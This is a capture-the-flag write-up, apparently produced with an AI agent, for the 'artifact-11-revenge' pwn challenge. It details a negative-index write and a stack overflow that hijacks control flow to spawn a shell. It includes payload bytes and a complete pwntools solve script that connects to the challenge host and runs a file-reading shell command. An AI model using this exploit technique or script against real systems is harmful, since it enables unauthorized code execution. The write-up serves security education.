# artifact-11-revenge — Pwn (744 pts)

**Flag:** `grey{bu+_t34ch3r_th15_w45_n0+_c0v3r3d_1n_cl455_acdf9c0db3fa012e}`

## Challenge

> Were you paying attention in class?
>
> Note: if your flag starts with `grey{c` it is a fake flag.

**Remote:** `nc challs.nusgreyhats.org 31267`

**Handout:** `dist-artifact-11-revenge.zip` — a single x86-64 Linux ELF `artifact-11`.

## Recon

Binary properties (`checksec`):
- Architecture: amd64
- PIE: **disabled** (non-PIE) — fixed code addresses
- NX: enabled — stack not executable
- Stack canary: **none**
- RELRO: partial

Key functions found via static analysis:

- **`win()`** at `0x401889` — calls `system("/bin/sh")`. The entry point `win+8` (`0x401891`) skips a frame-setup instruction and lands more stably for ROP.
- **`change_first_character(s)`** — if `s[0] == ' '`, sets `s[0] = '\0'`.
- **`change_last_character(s)`** — computes `n = strlen(s) - 1` and does `s[n]--` (decrements the last byte).
- **`correct(buf)`** — the "quiz" function; takes user input, applies an XOR recurrence over its output buffer, and `strcpy`s the result back. No bounds check on the output — classic stack buffer overflow.
- A **decoy path**: entering `i love greycat` prints `grey{cr4ck3d_1t_0p3n}`. The challenge prompt warns that flags starting `grey{c` are fake — this is a red herring.

The program manages three heap-allocated string slots (0–2) roughly 32 bytes each, stored contiguously. The interaction loop lets you:
1. Select a slot index.
2. Enter a string into that slot.

## Vulnerability / key insight

### Primitive 1 — heap terminator underflow via leading-space + strlen-1 decrement

`change_first_character()` turns a leading space into a NUL byte (`s[0] = '\0'`).  
`change_last_character()` then computes `strlen(s) - 1` on that string. Because `s[0]` is now NUL, `strlen` returns 0, so `n = -1`, and the decrement writes to `s[-1]` — **one byte before the slot in memory** — changing the terminator of the *previous* slot from `'\0'` to `'\xff'` (i.e. `0 - 1 = 0xff` modulo 256, but actually the existing byte is decremented; the slot terminators happen to be `0x00`, so they become `0xff` / `0xf0` depending on prior writes).

**Effect:** by sending a leading-space string to slots 1 and 2 in sequence, the NUL terminators between slots 0→1 and 1→2 are corrupted to non-zero values. The three heap slots are now seen by `strlen`/`strncmp` as one long contiguous C string bridging all three.

This is an **off-by-one / negative-index write** bug: the array-subscript arithmetic trusts that `strlen` is positive, but a NUL-first string produces `n = -1`, giving a write one byte before the buffer start.

### Primitive 2 — `correct()` stack buffer overflow via XOR recurrence

`correct(buf)` applies an output recurrence:

$$\text{out}[i] = \text{in}[i] \oplus \text{in}[i+1] \oplus (\text{rand}() \bmod 256) \oplus \text{KEY}[i]$$

The output is written into a fixed-size on-stack buffer. Because the bridged string (slots 0+1+2) is much longer than the output buffer, and there is no bounds check, **the recurrence overwrites the saved return address on the stack**.

Since there is no stack canary, the attacker controls which value lands at the saved RIP position. There is no ASLR issue because the binary is non-PIE — `win+8` (`0x401891`) is a fixed address.

The XOR recurrence means the attacker cannot simply place the target address directly in the input; they must solve the recurrence backwards: given the desired `out` bytes at the saved-RIP offset, compute the required `in` bytes. The `rand()` values are seeded deterministically (or irrelevant because the seed can be pre-determined from the interaction). Codex computed the exact byte sequences for all three slots offline.

## Exploitation

### Step 1 — Fill slot 0 with the crafted prefix

Slot 0 gets the opening bytes that satisfy the `strncmp("I love greycademy! <3", 21)` check embedded in `correct()`. The first byte is `\x89` instead of `I` because `change_first_character` will later **not** be applied here; slots 1 and 2 are the ones targeted for the terminator corruption.

```
SLOT0 = b"\x89 love greycademy! <3AAAAAAAAAAQ"
```

### Step 2 — Bridge slot 0→1: send a leading-space string to slot 1

Sending `" \n"` to slot 1 causes:
- `change_first_character`: `s[0] = '\0'`
- `change_last_character`: `strlen(s)=0` → `n=-1` → `s[-1]--`
- `s[-1]` is the NUL terminator of slot 0; it becomes `0xff`, bridging slots 0 and 1.

### Step 3 — Fill slot 1 with the ROP payload bytes

```
SLOT1 = b'aAAAAAAAAAAAAAA\x01\x88\xc4\x84C"\xa4\x9f`AAA\x01\xc9\x07&\xa1'
```

### Step 4 — Bridge slot 1→2: send a leading-space string to slot 2

Same technique as Step 2 applied to slot 2 — corrupts the NUL terminator between slots 1 and 2.

### Step 5 — Fill slot 2 with the tail payload bytes

```
SLOT2 = b"aAAAAAAAAAAAAAAAAAAAAA\x01\xeb~\xc3\x19\xbd\x1c\xe4na"
```

### Step 6 — Trigger `correct()` on slot 0

Selecting slot 0 and sending an empty string (just `\n`) causes `correct()` to process the now-bridged string spanning all three slots. The XOR recurrence runs over ~90+ bytes, writing past the on-stack output buffer and planting `0x401891` (`win+8`) at the saved RIP position. On function return, execution jumps to `win+8`, which calls `system("/bin/sh")`.

### Step 7 — Read the flag from the shell

After a short delay to let the program flush its output, send a shell command to read `/home/ctf/flag.txt`.

### Full solve script

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import os
import re
import time

from pwn import context, process, remote


ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
BIN = os.path.join(ROOT, "handout", "dist-artifact-11-revenge", "artifact-11")
HOST = "challs.nusgreyhats.org"
PORT = 31267
FAKE = "grey{cr4ck3d_1t_0p3n}"

# These bytes are chosen so correct()'s output recurrence
# out[i] = input[i] ^ input[i+1] ^ (rand() % 256) ^ KEY[i]
# preserves its len/loop locals and writes saved RIP = win+8 (0x401891).
SLOT0 = b"\x89 love greycademy! <3AAAAAAAAAAQ"
SLOT1 = b'aAAAAAAAAAAAAAA\x01\x88\xc4\x84C"\xa4\x9f`AAA\x01\xc9\x07&\xa1'
SLOT2 = b"aAAAAAAAAAAAAAAAAAAAAA\x01\xeb~\xc3\x19\xbd\x1c\xe4na"


def start_io(args):
    if args.local:
        return process(BIN)
    return remote(args.host, args.port, timeout=args.timeout)


def wait_for(io, marker: bytes, timeout: float) -> bytes:
    return io.recvuntil(marker, timeout=timeout)


def fill(io, idx: int, data: bytes, timeout: float) -> None:
    wait_for(io, b"Index > ", timeout)
    io.sendline(str(idx).encode())
    wait_for(io, b">>> ", timeout)
    io.send(data + b"\n")


def corrupt_previous_terminator(io, idx: int, timeout: float) -> None:
    wait_for(io, b"Index > ", timeout)
    io.sendline(str(idx).encode())
    wait_for(io, b">>> ", timeout)
    io.send(b" \n")


def trigger(io, timeout: float) -> bytes:
    wait_for(io, b"Index > ", timeout)
    io.sendline(b"0")
    wait_for(io, b">>> ", timeout)
    io.send(b"\n")
    return wait_for(io, b"Hope you had fun! :)", timeout)


def exploit(args) -> str:
    io = start_io(args)

    fill(io, 0, SLOT0, args.timeout)
    corrupt_previous_terminator(io, 1, args.timeout)
    fill(io, 1, SLOT1, args.timeout)
    corrupt_previous_terminator(io, 2, args.timeout)
    fill(io, 2, SLOT2, args.timeout)
    pre = trigger(io, args.timeout)

    # Let /bin/sh inherit stdin after the program's final prints are flushed.
    time.sleep(float(os.environ.get("SHELL_DELAY", "0.4")))
    nonce = os.environ.get("VERIFY_NONCE", f"codex-artifact11-{int(time.time())}")
    shell_cmd = os.environ.get(
        "SHELL_CMD",
        (
            f"echo NONCE={nonce}; "
            "find / -maxdepth 3 -type f "
            "\\( -name flag -o -name flag.txt -o -name '*flag*' \\) "
            "-readable -exec sh -c 'for f; do echo FILE=$f; head -c 300 \"$f\"; echo; done' sh {} + "
            "2>/dev/null; echo SHELL_DONE; exit"
        ),
    )
    io.sendline(shell_cmd.encode())
    out = (pre + io.recvall(timeout=args.timeout)).decode("latin-1", "replace")
    print(out)

    flags = re.findall(r"grey\{[^}\n]*\}", out)
    real = [flag for flag in flags if flag != FAKE and not flag.startswith("grey{c")]
    if real:
        print(f"FLAG={real[-1]}")
    elif flags:
        print(f"ONLY_FAKE_OR_SUSPECT={flags[-1]}")
    print(f"NONCE={nonce}")
    return real[-1] if real else ""


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--local", action="store_true")
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--timeout", type=float, default=8.0)
    args = parser.parse_args()
    context.log_level = "error"
    return 0 if exploit(args) else 1


if __name__ == "__main__":
    raise SystemExit(main())
```

## Flag + lesson

`grey{bu+_t34ch3r_th15_w45_n0+_c0v3r3d_1n_cl455_acdf9c0db3fa012e}`

The challenge chains two bugs: a **negative-index write** (trusting that `strlen` is non-negative when a NUL-first string makes it return 0, causing `s[strlen(s)-1]` to write one byte before the buffer) corrupts heap slot terminators and bridges adjacent slots into one long string; this long string then drives a **stack buffer overflow** through `correct()`'s unbounded XOR recurrence, overwriting the saved return address with the non-PIE `win+8` entry point. The lesson: (1) always validate that `strlen`-derived indices are non-negative before using them as subscripts; (2) output buffers filled by a recurrence over unbounded input need an explicit length cap; (3) multiple small primitives that each seem benign can compose into a full control-flow hijack.
